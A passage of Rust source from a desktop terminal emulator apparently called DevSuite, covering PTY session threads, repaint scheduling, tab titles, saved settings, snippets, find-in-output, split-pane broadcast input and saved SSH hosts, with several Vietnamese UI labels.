        let cb = Cb { wsl: (profile.id == "wsl").then(String::new), nonce, no_c: profile.id == "cmd", ..Default::default() };
        let parser = Arc::new(Mutex::new(vt100::Parser::new_with_callbacks(nz(size.0), nz(size.1), scrollback_lines(scrollback), cb)));
        let done = Arc::new(AtomicBool::new(false));
        let exit: Arc<Mutex<Option<u32>>> = Arc::new(Mutex::new(None));
        let killer = child.clone_killer();
        let pop_vp: Arc<Mutex<Option<egui::ViewportId>>> = Arc::new(Mutex::new(None));
        {
            let (parser, done, ctx, writer, drawn, pop_vp) = (parser.clone(), done.clone(), ctx.clone(), writer.clone(), drawn.clone(), pop_vp.clone());
            let (note_ctx, note_pop) = (ctx.clone(), pop_vp.clone());
            // Its own window when popped out (repainting it repaints the window it lives in),
            // else the main one while the terminal is on screen.
            let repaint = move |after: std::time::Duration| {
                let pop = *pop_vp.lock().unwrap();
                match repaint_target(pop, drawn.load(Ordering::Relaxed), ctx.cumulative_frame_nr()) {
                    Repaint::Popup(vp) => ctx.request_repaint_after_for(after, vp),
                    Repaint::Main => ctx.request_repaint_after(after),
                    Repaint::No => {}
                }
            };
            // A ConPTY's output stays open until it is closed, also when the shell is gone: only
            // the process itself tells that it ended.
            {
                let (parser, done, exit, repaint) = (parser.clone(), done.clone(), exit.clone(), repaint.clone());
                std::thread::Builder::new()
                    .name("pty-wait".into())
                    .spawn(move || {
                        let code = child.wait().ok().map(|st| st.exit_code());
                        // Its last output is still on the way through the console.
                        std::thread::sleep(std::time::Duration::from_millis(120));
                        {
                            let mut g = parser.lock().unwrap();
                            let line = g.callbacks().abs_cursor(g.screen());
                            let col = g.screen().cursor_position().1;
                            g.callbacks_mut().shell_ended(line, col, code);
                        }
                        *exit.lock().unwrap() = code;
                        done.store(true, Ordering::SeqCst);
                        repaint(std::time::Duration::ZERO);
                    })
                    .map_err(|e| e.to_string())?;
            }
            std::thread::Builder::new()
                .name("pty-read".into())
                .spawn(move || {
                    let mut buf = vec![0u8; 64 * 1024];
                    loop {
                        match reader.read(&mut buf) {
                            Ok(0) | Err(_) => break,
                            Ok(n) => {
                                let (replies, noted) = {
                                    let mut p = parser.lock().unwrap();
                                    let had = p.callbacks().note.is_some();
                                    p.process(&buf[..n]);
                                    (std::mem::take(&mut p.callbacks_mut().replies), !had && p.callbacks().note.is_some())
                                };
                                // A long command finished: one frame even while the terminal is
                                // hidden, so its toast shows now (see Terminal::popups). Only when
                                // the note is new: while nobody takes it (DevSuite locked) a busy
                                // program must not cost a frame per read.
                                if noted && note_pop.lock().unwrap().is_none() {
                                    note_ctx.request_repaint();
                                }
                                if !replies.is_empty() {
                                    let mut w = writer.lock().unwrap();
                                    let _ = w.write_all(&replies);
                                    let _ = w.flush();
                                }
                                // Only while the terminal is on screen, and at most ~30 times a
                                // second: a busy program in a hidden tab costs no frames.
                                repaint(std::time::Duration::from_millis(33));
                            }
                        }
                    }
                    done.store(true, Ordering::SeqCst);
                    repaint(std::time::Duration::ZERO);
                })
                .map_err(|e| e.to_string())?;
        }
        Ok(Self { profile: profile.clone(), cwd: cwd.to_path_buf(), parser, writer, master: pair.master, killer, done, size, sel: None, id, dir_ok: Mutex::new(None), shown_ok: Mutex::new(None), name: None, color: None, pop_vp, exit, mouse: None })
    }

    fn send(&mut self, b: &[u8]) {
        // Nobody reads the input of an ended shell: once its pipe is full a write would wait forever.
        if self.done.load(Ordering::SeqCst) {
            return;
        }
        let mut w = self.writer.lock().unwrap();
        let _ = w.write_all(b);
        let _ = w.flush();
    }

    fn paste(&mut self, text: &str) {
        let bracketed = self.parser.lock().unwrap().screen().bracketed_paste();
        self.send(&paste_payload(text, bracketed));
    }

    /// Closing this tab asks first (see close_needs_confirm).
    fn busy(&self) -> bool {
        let running = self.parser.lock().unwrap().callbacks().blocks.last().is_some_and(Block::running);
        close_needs_confirm(self.profile.id, self.done.load(Ordering::SeqCst), running)
    }

    /// What runs in this tab, for the close confirmation: the command, else the session.
    fn busy_what(&self) -> String {
        let g = self.parser.lock().unwrap();
        match g.callbacks().blocks.last().filter(|b| b.running()) {
            Some(b) if !b.cmd.is_empty() => b.cmd.clone(),
            _ => self.profile.name.clone(),
        }
    }

    fn resize(&mut self, rows: u16, cols: u16) {
        if (rows, cols) != self.size && rows > 1 && cols > 1 {
            self.size = (rows, cols);
            resize_parser(&mut self.parser.lock().unwrap(), rows, cols);
            let _ = self.master.resize(PtySize { rows, cols, pixel_width: 0, pixel_height: 0 });
            self.sel = None;
        }
    }

    fn title(&self) -> String {
        if let Some(n) = &self.name {
            return n.clone();
        }
        if self.profile.id == "agent" {
            return self.profile.name.clone();
        }
        let (t, cmd) = {
            let g = self.parser.lock().unwrap();
            let cb = g.callbacks();
            // A command running for a moment already: quick ones do not make the tab flicker.
            let cmd = cb.blocks.last().filter(|b| b.running() && b.start.is_some_and(|(_, at)| at.elapsed().as_secs() >= 2)).map(|b| b.cmd.clone());
            (cb.title.clone(), cmd)
        };
        let shown = shown_title(&t, &self.profile.name);
        if !is_exe_title(&shown, &self.profile.exe) {
            return shown;
        }
        let dir = self.shown_dir();
        let folder = if dirs::home_dir().is_some_and(|h| h == dir) { None } else { dir.file_name().map(|n| n.to_string_lossy().into_owned()) };
        plain_title(cmd.as_deref(), folder.as_deref(), &self.profile.name)
    }

    /// The folder the shell is in now (reported by our hook, with the nonce), else the one it
    /// started in. New tabs, agents and restored tabs start here.
    fn cur_dir(&self) -> PathBuf {
        let d = self.parser.lock().unwrap().callbacks().cwd.clone();
        self.existing(d, &self.dir_ok)
    }

    /// The folder last reported by anything (also OSC 9;9 / OSC 7 without the nonce, which
    /// program output can forge), else cur_dir. Only for showing and for resolving links.
    fn shown_dir(&self) -> PathBuf {
        let d = self.parser.lock().unwrap().callbacks().shown.clone();
        if d.is_none() {
            return self.cur_dir();
        }
        self.existing(d, &self.shown_ok)
    }

    /// `d` if it is a folder, else the start folder. Whether it exists is looked up once per
    /// folder (kept in `cache`), not on every frame.
    fn existing(&self, d: Option<PathBuf>, cache: &Mutex<Option<(PathBuf, bool)>>) -> PathBuf {
        let Some(d) = d else { return self.cwd.clone() };
        let mut seen = cache.lock().unwrap();
        if seen.as_ref().is_none_or(|(p, _)| *p != d) {
            let ok = d.is_dir();
            *seen = Some((d.clone(), ok));
        }
        if seen.as_ref().is_some_and(|s| s.1) { d } else { self.cwd.clone() }
    }

    /// The ended shell's exit code.
    fn exit_code(&self) -> Option<u32> {
        *self.exit.lock().unwrap()
    }

    /// Whether something is selected (cheap: no text is read).
    fn has_sel(&self) -> bool {
        self.sel.is_some_and(|(a, b)| a != b)
    }

    fn selected_text(&self) -> Option<String> {
        let sel = self.sel.filter(|(a, b)| a != b)?;
        sel_text(&mut self.parser.lock().unwrap(), sel)
    }
}

/// The tab title for the shell's window title `title`: its last path segment (shells often put
/// the full exe path there), the whole title when that is empty ("user@host: /"), else `profile`.
fn shown_title(title: &str, profile: &str) -> String {
    let t = title.trim();
    if t.is_empty() {
        return profile.to_string();
    }
    let last = t.rsplit(['\\', '/']).next().unwrap_or(t).trim();
    if last.is_empty() { t.to_string() } else { last.to_string() }
}

/// Whether the window title is only the shell's own program ("powershell.exe", which every such tab
/// would read), so the tab can say something better.
fn is_exe_title(shown: &str, exe: &str) -> bool {
    exe.rsplit(['\\', '/']).next().is_some_and(|f| !f.is_empty() && f.eq_ignore_ascii_case(shown))
}

/// The tab title of a shell that set none: the command it runs, else its folder (None: the home
/// folder), else the profile's name.
fn plain_title(cmd: Option<&str>, folder: Option<&str>, profile: &str) -> String {
    let cmd = cmd.and_then(|c| c.lines().next()).map(str::trim).filter(|c| !c.is_empty());
    cmd.or(folder).unwrap_or(profile).to_string()
}

/// Whether a terminal last drawn in frame `drawn` is still on screen at frame `now` (drawn in
/// this frame or the one before): its shells' output then asks for a repaint.
fn shown_lately(drawn: u64, now: u64) -> bool {
    drawn != 0 && drawn + 2 >= now
}

/// Which window a tab's output repaints.
#[derive(Debug, PartialEq)]
enum Repaint {
    /// The tab's own window (it is popped out): always, it is on screen.
    Popup(egui::ViewportId),
    /// The window the Terminal is drawn in.
    Main,
    /// Nothing: the terminal is not on screen.
    No,
}

/// `pop`: the tab's own window, if it is popped out; `drawn` / `now`: see shown_lately.
fn repaint_target(pop: Option<egui::ViewportId>, drawn: u64, now: u64) -> Repaint {
    match pop {
        Some(vp) => Repaint::Popup(vp),
        None if shown_lately(drawn, now) => Repaint::Main,
        None => Repaint::No,
    }
}

/// The viewport kit::popup_window opens for a popped-out tab with key `key`, for the pty
/// reader to repaint and the tab strip's chip to bring up.
fn popup_vp(key: u64) -> egui::ViewportId {
    crate::kit::popup_viewport_id(&popup_key(key))
}

/// The kit::popup_window key of a popped-out tab.
fn popup_key(key: u64) -> (&'static str, u64) {
    ("term-tab", key)
}

impl Drop for Session {
    fn drop(&mut self) {
        let _ = self.killer.kill();
    }
}

/// Resizes the grid and keeps the lines absolute. Parser::set_size (not Screen::set_size)
/// reports the rows a shorter screen pushes off a full scrollback; whatever else moves the
/// cursor's line (vt100 puts blank rows on top when it grows past what it kept) is taken out
/// of `dropped`, so every block stays on its text.
fn resize_parser(p: &mut vt100::Parser<Cb>, rows: u16, cols: u16) {
    let before = p.callbacks().abs_cursor(p.screen());
    p.set_size(nz(rows), nz(cols));
    let after = p.callbacks().abs_cursor(p.screen());
    let cb = p.callbacks_mut();
    cb.dropped = (cb.dropped + before).saturating_sub(after);
}

fn nz(v: u16) -> NonZeroU16 {
    NonZeroU16::new(v.max(1)).unwrap()
}

#[derive(serde::Serialize, serde::Deserialize)]
struct Saved {
    font: f32,
    profile: String,
    #[serde(default)]
    ssh: Vec<SshHost>,
    #[serde(default)]
    colors: Colors,
    #[serde(default)]
    snippets: Vec<Snippet>,
    /// The user's own shell profiles.
    #[serde(default)]
    custom: Vec<CustomProfile>,
    /// Ask before a paste with line breaks in it.
    #[serde(default = "yes")]
    paste_warn: bool,
    /// Copy the selection to the clipboard as soon as the mouse lets go.
    #[serde(default)]
    copy_on_select: bool,
    /// Close a tab whose shell ended without an error (exit, Ctrl+D).
    #[serde(default)]
    close_on_exit: bool,
    /// Flash the taskbar button when a long command ends while DevSuite is in the background.
    #[serde(default = "yes")]
    flash: bool,
    /// Open the Terminal tab's tabs again (folder, name, colour) at the next start.
    #[serde(default = "yes")]
    restore: bool,
    /// The Terminal tab's tabs when last seen, and which one was active.
    #[serde(default)]
    tabs: Vec<SavedTab>,
    #[serde(default)]
    active_tab: usize,
    /// Lines of scrollback each new tab keeps.
    #[serde(default = "default_scrollback")]
    scrollback: usize,
}

fn yes() -> bool {
    true
}

fn default_scrollback() -> usize {
    5000
}

/// The scrollback choices offered (lines).
const SCROLLBACK_CHOICES: [usize; 4] = [1000, 5000, 10000, 20000];

/// A line count with a space between thousands, as the choices are shown: 20000 is "20 000".
fn fmt_lines(n: usize) -> String {
    let s = n.to_string();
    let mut out = String::new();
    for (i, c) in s.chars().enumerate() {
        if i > 0 && (s.len() - i) % 3 == 0 {
            out.push(' ');
        }
        out.push(c);
    }
    out
}

/// A scrollback length as used: a hand-edited or broken setting is kept between 500 and 20 000
/// lines (every line kept costs memory in each tab).
fn scrollback_lines(n: usize) -> usize {
    n.clamp(500, 20000)
}

/// A tab as saved for the next start (shell tabs only: an ssh or agent tab is not opened again).
#[derive(Clone, Default, PartialEq, Debug, serde::Serialize, serde::Deserialize)]
#[serde(default)]
struct SavedTab {
    profile: String,
    dir: String,
    name: Option<String>,
    color: Option<usize>,
}

/// The tabs to open at start from what was saved: an unknown profile becomes `default`, a
/// folder that is gone becomes `home`, a colour out of range none, a name as if typed.
fn restore_plan(saved: &[SavedTab], keys: &[String], default: &str, home: &Path) -> Vec<(String, PathBuf, Option<String>, Option<usize>)> {
    saved
        .iter()
        .take(12)
        .map(|t| {
            let key = if keys.iter().any(|k| *k == t.profile) { t.profile.clone() } else { default.to_string() };
            let dir = PathBuf::from(&t.dir);
            let dir = if !t.dir.is_empty() && !is_remote(&t.dir) && dir.is_dir() { dir } else { home.to_path_buf() };
            (key, dir, t.name.as_deref().and_then(tab_name), t.color.filter(|&c| c < TAB_COLORS.len()))
        })
        .collect()
}

/// A saved command line, pasted at the prompt from the snippet palette (never run: the user
/// presses Enter).
#[derive(Clone, Default, PartialEq, Debug, serde::Serialize, serde::Deserialize)]
struct Snippet {
    name: String,
    text: String,
}

/// The snippets, one list for the Terminal tab and Code's panel.
fn snippets_cell() -> &'static Mutex<Vec<Snippet>> {
    static C: std::sync::OnceLock<Mutex<Vec<Snippet>>> = std::sync::OnceLock::new();
    C.get_or_init(|| Mutex::new(read_saved().map(|s| s.snippets).unwrap_or_default()))
}

/// The snippets matching `query` (every word in the name or the text, any case), in order.
fn filter_snippets(list: &[Snippet], query: &str) -> Vec<usize> {
    let words: Vec<String> = query.split_whitespace().map(str::to_lowercase).collect();
    list.iter()
        .enumerate()
        .filter(|(_, s)| {
            let hay = format!("{}\n{}", s.name, s.text).to_lowercase();
            words.iter().all(|w| hay.contains(w.as_str()))
        })
        .map(|(i, _)| i)
        .collect()
}

/// What a snippet (or a dropped path, or a command typed in again) types at the prompt: one line
/// with none of the line breaks paste_payload sends as Enter, so nothing runs until the user
/// presses Enter.
fn snippet_paste_text(text: &str) -> String {
    let one: String = text.chars().map(|c| if matches!(c, '\r' | '\n' | '\u{85}' | '\u{2028}' | '\u{2029}') { ' ' } else { c }).collect();
    one.trim().to_string()
}

/// Tab colours: (name, rgb).
const TAB_COLORS: &[(&str, [u8; 3])] = &[
    ("Đỏ", [0xe5, 0x48, 0x4d]),
    ("Cam", [0xf0, 0x8c, 0x2e]),
    ("Vàng", [0xd9, 0xb3, 0x1a]),
    ("Xanh lá", [0x2e, 0xa0, 0x43]),
    ("Xanh ngọc", [0x14, 0xb8, 0xa6]),
    ("Xanh dương", [0x2f, 0x6f, 0xe4]),
    ("Tím", [0x8b, 0x5c, 0xf6]),
    ("Hồng", [0xdb, 0x4c, 0x9b]),
];

fn tab_rgb(i: usize) -> Option<Color32> {
    TAB_COLORS.get(i).map(|(_, c)| Color32::from_rgb(c[0], c[1], c[2]))
}

/// Amber for the broadcast-input warning.
const WARN_AMBER: Color32 = Color32::from_rgb(0xd9, 0x8a, 0x00);

/// Broadcast input: the pane that also gets what is typed in pane `focused`, i.e. the other
/// half of the split `focused` is in. None when broadcast is off or `focused` is not split.
fn mirror_target(split: Option<(u64, u64, bool)>, focused: u64, on: bool) -> Option<u64> {
    let (a, b, _) = split.filter(|_| on)?;
    if a == focused {
        Some(b)
    } else if b == focused {
        Some(a)
    } else {
        None
    }
}

/// The whole scrollback and screen as a text file: trailing spaces and blank lines off.
fn export_text(lines: &[String]) -> String {
    let mut out: Vec<&str> = lines.iter().map(|l| l.trim_end()).collect();
    while out.last().is_some_and(|l| l.is_empty()) {
        out.pop();
    }
    let mut s = out.join("\r\n");
    s.push_str("\r\n");
    s
}

/// The suggested file name for an export: terminal-<tab title>-<date>-<time>.txt, with only
/// characters Windows allows in a name.
fn export_file_name(title: &str, stamp: &str) -> String {
    let clean: String = title.chars().map(|c| if c.is_alphanumeric() || "-_. ".contains(c) { c } else { '-' }).collect();
    let clean: String = clean.split(|c: char| c == ' ' || c == '-').filter(|w| !w.is_empty()).collect::<Vec<_>>().join("-");
    let clean: String = clean.trim_matches('.').chars().take(40).collect();
    if clean.is_empty() { format!("terminal-{stamp}.txt") } else { format!("terminal-{clean}-{stamp}.txt") }
}

/// What a pane sent to its shell, so broadcast input can send the same to the other pane.
enum Sent {
    Bytes(Vec<u8>),
    Paste(String),
}

/// The terminal's own colors: dark by default, whatever the app theme is.
#[derive(Clone, PartialEq, serde::Serialize, serde::Deserialize)]
#[serde(default)]
pub struct Colors {
    /// A preset id, "app" (follow the app theme) or "custom" (the two colors below).
    preset: String,
    bg: [u8; 3],
    fg: [u8; 3],
}

impl Default for Colors {
    fn default() -> Self {
        Self { preset: "dark".into(), bg: [0x1e, 0x1e, 0x1e], fg: [0xcc, 0xcc, 0xcc] }
    }
}

/// (id, name, background, text).
const COLOR_PRESETS: &[(&str, &str, u32, u32)] = &[
    ("dark", "Tối", 0x1e1e1e, 0xcccccc),
    ("black", "Đen (cmd)", 0x0c0c0c, 0xcccccc),
    ("onedark", "One Dark", 0x282c34, 0xabb2bf),
    ("dracula", "Dracula", 0x282a36, 0xf8f8f2),
    ("solarized", "Solarized Dark", 0x002b36, 0x93a1a1),
    ("navy", "Xanh đêm", 0x0f1b2d, 0xd6deeb),
    ("green", "Xanh lá cổ điển", 0x0a0f0a, 0x33d17a),
    ("light", "Sáng", 0xfbfbfc, 0x1f2328),
];

impl Colors {
    /// Background and text for the grid.
    fn pair(&self, p: &Palette) -> (Color32, Color32) {
        let h = |v: u32| Color32::from_rgb((v >> 16) as u8, (v >> 8) as u8, v as u8);
        match self.preset.as_str() {
            "app" => (term_bg(p), p.fg),
            "custom" => (Color32::from_rgb(self.bg[0], self.bg[1], self.bg[2]), Color32::from_rgb(self.fg[0], self.fg[1], self.fg[2])),
            id => COLOR_PRESETS.iter().find(|x| x.0 == id).map(|x| (h(x.2), h(x.3))).unwrap_or((h(0x1e1e1e), h(0xcccccc))),
        }
    }

    /// The palette everything inside a terminal pane is drawn with (grid, command blocks, pills).
    fn palette(&self, p: &Palette) -> Palette {
        if self.preset == "app" {
            return Palette { bg: term_bg(p), ..*p };
        }
        let (bg, fg) = self.pair(p);
        let lum = (0.299 * bg.r() as f32 + 0.587 * bg.g() as f32 + 0.114 * bg.b() as f32) / 255.0;
        let m = crate::kit::mix;
        Palette { dark: lum < 0.5, bg, bg2: m(bg, fg, 0.07), bg3: m(bg, fg, 0.13), panel: m(bg, fg, 0.07), fg, fg2: m(fg, bg, 0.28), fg3: m(fg, bg, 0.5), border: m(bg, fg, 0.2), sel: m(bg, p.accent, 0.4), ..*p }
    }
}

fn colors_cell() -> &'static std::sync::Mutex<Colors> {
    static C: std::sync::OnceLock<std::sync::Mutex<Colors>> = std::sync::OnceLock::new();
    C.get_or_init(|| {
        let s: Option<Saved> = std::fs::read_to_string(saved_path()).ok().and_then(|t| serde_json::from_str(t.trim_start_matches('\u{feff}')).ok());
        std::sync::Mutex::new(s.map(|s| s.colors).unwrap_or_default())
    })
}

/// The colors every terminal (the tab and Code's panel) is drawn with.
fn colors() -> Colors {
    colors_cell().lock().unwrap().clone()
}

/// The saved SSH connections, one list for the Terminal tab and Code's panel.
fn ssh_cell() -> &'static Mutex<Vec<SshHost>> {
    static C: std::sync::OnceLock<Mutex<Vec<SshHost>>> = std::sync::OnceLock::new();
    C.get_or_init(|| Mutex::new(read_saved().map(|s| s.ssh).unwrap_or_default()))
}

fn read_saved() -> Option<Saved> {
    std::fs::read_to_string(saved_path()).ok().and_then(|t| serde_json::from_str(t.trim_start_matches('\u{feff}')).ok())
}

/// The one setting an instance just changed (see Terminal::persist).
enum Changed {
    Font,
    Profile,
    Ssh,
    Colors,
    Snippets,
    Custom,
    PasteWarn,
    CopyOnSelect,
    CloseOnExit,
    Flash,
    Restore,
    Tabs,
    Scrollback,
}

fn saved_path() -> PathBuf {
    devsuite_server::default_data_dir().join("native-terminal.json")
}

pub struct Terminal {
    tabs: Vec<Session>,
    active: usize,
    profiles: Vec<Profile>,
    font: f32,
    default_profile: String,
    error: Option<String>,
    next_id: u64,
    /// The first frame after opening asks for keyboard focus.
    want_focus: bool,
    /// Test switch DEVSUITE_NATIVE_TERM_RUN=<command>: typed into the first tab once.
    demo: Option<String>,
    /// Set when this terminal lives in Code's bottom panel: new tabs start here and the global
    /// shortcuts (Ctrl+Shift+T, Ctrl+=/-) are left to the editor.
    embedded: Option<PathBuf>,
    /// Find in the output (Ctrl+Shift+F): the query, the matching line numbers (0 = oldest line
    /// of the scrollback) and the current match.
    find: Option<Find>,
    /// Two tabs shown together: (first id, second id, side by side).
    split: Option<(u64, u64, bool)>,
    demo_split: bool,
    /// Test switch DEVSUITE_NATIVE_TERM_COLORS=<preset>: that preset (not saved) with the color
    /// menu open.
    demo_colors: bool,
    /// The colors menu is open. Kept here, not in egui's one-popup slot, so the color pickers
    /// inside it (popups themselves) do not close it.
    colors_open: bool,
    /// A color was changed and is not saved yet (saved when the mouse button is up).
    colors_dirty: bool,
    /// The add / edit form for a saved SSH connection (the list is ssh_cell).
    ssh_form: Option<(Option<usize>, SshHost)>,
    /// A tab being renamed: (tab id, text, focus the field on the next frame).
    rename: Option<(u64, String, bool)>,
    /// The user closed the last tab: show the empty state instead of opening a new one.
    closed_all: bool,
    /// "Split" picked in a pane's right-click menu: side by side (true) or one above the other.
    menu_split: Option<bool>,
    /// Broadcast input: what is typed in one half of the split goes to the other half too.
    broadcast: bool,
    /// The snippet palette (Ctrl+Shift+P), when open.
    snips: Option<SnipPalette>,
    /// "Save output to file" asked for this tab (by id), done after the frame's borrows end.
    export: Option<u64>,
    /// Ask before pasting text with line breaks (each line may run as a command).
    paste_warn: bool,
    /// Copy what is selected with the mouse at once (no Ctrl+C needed).
    copy_on_select: bool,
    /// See `Saved::flash`.
    flash: bool,
    /// A paste waiting for the user's yes.
    paste_ask: Option<PasteAsk>,
    /// Reopen the tabs at the next start (the Terminal tab only, not Code's panel).
    restore: bool,
    /// The tabs as last saved (compared each frame; written when they change), and the active
    /// one among them.
    saved_tabs: Vec<SavedTab>,
    saved_active: usize,
    /// The saved tabs were opened again (or there were none): from now on they are saved.
    restored: bool,
    /// The profile editor, when open.
    prof_ed: Option<ProfileEditor>,
    /// The frame this terminal was last drawn in (+1, 0 = never), read by the pty readers.
    drawn: Arc<AtomicU64>,
    /// Tabs waiting for the user's yes before they close (one of them is busy).
    close_ask: Option<Vec<u64>>,
    /// Tabs closed lately, newest last, for "Reopen closed tab".
    closed: Vec<ClosedTab>,
    /// A saved SSH connection waiting for "Xoá" to be pressed again: its index.
    ssh_del_ask: Option<usize>,
    /// The tab last scrolled into view in the strip, its place and the strip's room then: another
    /// active tab, another place (dragged, or tabs before it closed) or width scrolls again.
    strip_seen: (u64, usize, f32),
    /// Tabs popped out into their own windows (drawn by popups, not in the tab strip).
    popped: Vec<PopTab>,
    /// A popped-out tab is being drawn: pane and find_bar work on it (see popup_body).
    in_popup: bool,
    /// "Open in its own window" picked for this tab (by id), done after the tab strip.
    pop_req: Option<u64>,
    /// Width of the buttons at the right of the tab strip last frame: the tabs share what is left.
    strip_right_w: f32,
    /// Lines of scrollback a new tab keeps (a setting; open tabs keep theirs).
    scrollback: usize,
    /// Ctrl+wheel zoom gathered towards the next font step (see wheel_zoom).
    zoom_acc: f32,
    /// Close a tab whose shell ended without an error (a setting).
    close_on_exit: bool,
    /// "Close tab" pressed on an ended shell's notice: its tab (by id), closed next frame.
    close_req: Option<u64>,
    /// Where the split's divider is: the first pane's share of the room (0…1).
    split_ratio: f32,
    /// Wheel movement (px) not yet a whole line (see wheel_lines).
    scroll_acc: f32,
    /// The scrollbar thumb being dragged: its tab and where on the thumb the pointer holds it.
    bar_grab: Option<(u64, f32)>,
    /// A dialog or a tab's name field was open as this frame began: the key that closes it
    /// (Enter, Esc) must not reach the shell too.
    keys_taken: bool,
    /// The SSH form just opened: the keyboard goes to its first field.
    ssh_focus: bool,
    /// Test switch DEVSUITE_NATIVE_TERM_DIALOG=paste|close|profile|snippet (screenshots only):
    /// that dialog, open with made-up content.
    demo_dialog: Option<String>,
}

/// A tab in its own window. The session is the same one (its shell keeps running).
struct PopTab {
    /// The window's key: the tab's id when it was popped out (a restarted shell keeps the window).
    key: u64,
    tab: Session,
    /// That window's own find bar.
    find: Option<Find>,
    /// Take the keyboard on the next frame.
    want_focus: bool,
}

/// A closed tab as it can be opened again.
struct ClosedTab {
    profile: Profile,
    dir: PathBuf,
    name: Option<String>,
    color: Option<usize>,
}

/// A multi-line paste held back until the user confirms it.
struct PasteAsk {
    /// The tab it goes to, and the other half of a broadcast split, which gets it too.
    tab: u64,
    mirror: Option<u64>,
    text: String,
    dont_ask: bool,
}

#[derive(Default)]
struct ProfileEditor {
    /// The add / edit form: (index in custom_cell being edited, the profile, make it the default).
    form: Option<(Option<usize>, CustomProfile, bool)>,
    /// A delete waiting for "Xoá" to be pressed again: the index.
    confirm_del: Option<usize>,
    focus: bool,
}

#[derive(Default)]
struct SnipPalette {
    query: String,
    /// The highlighted row, an index into the filtered list.
    cur: usize,
    focus: bool,
    /// The add / edit form: (index being edited, the snippet).
    form: Option<(Option<usize>, Snippet)>,
    /// A delete waiting for "Xoá" to be pressed again: the snippet's index.
    confirm_del: Option<usize>,
}

impl SnipPalette {
    /// The add form filled with a command that was run, as the one line a snippet is.
    fn with_command(cmd: &str) -> Self {
        SnipPalette { form: Some((None, Snippet { name: String::new(), text: snippet_paste_text(cmd) })), focus: true, ..Default::default() }
    }
}

/// The font size Ctrl+0 goes back to.
const DEFAULT_FONT: f32 = 13.5;

#[derive(Clone, Default, serde::Serialize, serde::Deserialize)]
pub struct SshHost {
    name: String,
    /// user@host
    target: String,
    port: u16,
    /// Private key file (optional).
    key: String,
}

impl SshHost {
    fn args(&self) -> Vec<String> {
        let mut a = vec![];
        if self.port != 0 && self.port != 22 {
            a.extend(["-p".to_string(), self.port.to_string()]);
        }
        if !self.key.trim().is_empty() {
            a.extend(["-i".to_string(), self.key.trim().to_string()]);
        }
        a.push(self.target.trim().to_string());
        a
    }
}

/// Host aliases from ~/.ssh/config (no wildcards), read-only.
fn ssh_config_hosts() -> Vec<String> {
    let Some(home) = dirs::home_dir() else { return vec![] };
    let text = std::fs::read_to_string(home.join(".ssh").join("config")).unwrap_or_default();
    let mut v = vec![];
    for l in text.lines() {
        let l = l.trim();
        let mut it = l.splitn(2, |c: char| c.is_whitespace() || c == '=');
        if it.next().is_some_and(|k| k.eq_ignore_ascii_case("host")) {
            for h in it.next().unwrap_or("").split_whitespace() {
                // A name starting with '-' would reach ssh as an option: never offered.
                if !h.contains(['*', '?', '!']) && ssh_target_problem(h).is_none() && !v.iter().any(|x| x == h) {
                    v.push(h.to_string());
                }
            }
        }
    }
    v
}

#[derive(Default)]
struct Find {
    query: String,
    case: bool,
    /// The query is a regular expression.
    regex: bool,
    /// Lines with a match (0 = oldest line of the scrollback).
    hits: Vec<usize>,
    /// Matches in all, several per line counted.
    count: usize,
    /// The regular expression does not compile: why.
    error: Option<String>,
    cur: usize,
    /// Absolute line of `hits`' line 0 when they were found (lines dropped off the top then).
    base: usize,
    focus: bool,
    searched: Option<(String, bool, bool, u64)>,
    /// The compiled query, for drawing the matches.
    re: Option<regex::Regex>,
}

/// The matcher for a find query: the text as is, or a regular expression; any case unless
/// `case`. Ok(None) for an empty query, Err with the reason for a broken expression.
fn find_regex(query: &str, case: bool, regex: bool) -> Result<Option<regex::Regex>, String> {
    if query.is_empty() {
        return Ok(None);
    }
    let pat = if regex { query.to_string() } else { regex::escape(query) };
    regex::RegexBuilder::new(&pat).case_insensitive(!case).size_limit(1 << 20).build().map(Some).map_err(|e| e.to_string().lines().last().unwrap_or("").trim().to_string())
}

/// The lines with a match and the number of matches in all (empty matches not counted).
fn search_lines(lines: &[String], re: &regex::Regex) -> (Vec<usize>, usize) {
    let (mut hits, mut count) = (vec![], 0);
    for (i, l) in lines.iter().enumerate() {
        let n = re.find_iter(l).filter(|m| !m.is_empty()).count();
        if n > 0 {
            hits.push(i);
            count += n;
        }
    }
    (hits, count)
}

/// Width of the find field when the bar has `room` px: 260 when it fits, else what is left after
/// the buttons and the match count (about 300 px), never under 110.
fn find_field_width(room: f32) -> f32 {
    if room.is_nan() { 260.0 } else { (room - 300.0).clamp(110.0, 260.0) }
}

/// Width of a dialog that wants `want` px in a window `room` px wide: what is left of the window
/// after the dialog's margins (a popped-out tab's window can be 360 px), never under 260.
fn dialog_width(want: f32, room: f32) -> f32 {
    if room.is_nan() { want } else { want.min(room - 84.0).max(260.0) }
}

/// After a new search: the index of the first hit at or after absolute line `prev` (the match
/// that was current), the last hit when it was dropped and nothing newer matches.
fn follow_hit(hits: &[usize], base: usize, prev: usize) -> usize {
    hits.partition_point(|h| h + base < prev).min(hits.len().saturating_sub(1))
}

/// The matches in one line as (first char, chars), for drawing them over the grid.
fn match_spans(line: &str, re: &regex::Regex) -> Vec<(usize, usize)> {
    re.find_iter(line).filter(|m| !m.is_empty()).map(|m| (line[..m.start()].chars().count(), m.as_str().chars().count())).collect()
}

impl Terminal {
    /// Work that closing DevSuite would cut off (see `ToolHooks` in main.rs).
    pub fn busy(&self) -> Option<String> {
        let v: Vec<String> = self.tabs.iter().chain(self.popped.iter().map(|x| &x.tab)).filter(|t| t.busy()).map(|t| t.busy_what()).collect();
        (!v.is_empty()).then(|| v.join(", "))
    }


    /// Separate windows for pieces of this tool that the user popped out (see kit::popup_window).
    /// Called by main.rs every frame, also while this tool is hidden or itself popped out.
    /// Each popped-out tab gets a window with its terminal and find bar; "back" or closing the
    /// window puts it back as a tab with its shell still running.
    pub fn popups(&mut self, ctx: &egui::Context, p: &crate::theme::Palette) {
        // The Terminal is not on screen (another tool, Code's panel hidden): a long command that
        // finished says so now, not only once the user comes back to it. Minimised is the same.
        if ctx.input(|i| i.viewport().minimized == Some(true)) || !shown_lately(self.drawn.load(Ordering::Relaxed), ctx.cumulative_frame_nr()) {
            for t in &self.tabs {
                let note = t.parser.lock().unwrap().callbacks_mut().note.take();
                if let Some((cmd, ok, d)) = note {
                    toast_note(ctx, cmd, ok, d, self.flash);
                }
            }
        }
        if self.popped.is_empty() {
            return;
        }
        let list = std::mem::take(&mut self.popped);
        let (mut keep, mut back) = (Vec::with_capacity(list.len()), vec![]);
        for pt in list {
            let PopTab { key, tab, mut find, mut want_focus } = pt;
            let title = tab.title();
            let mut slot = Some(tab);
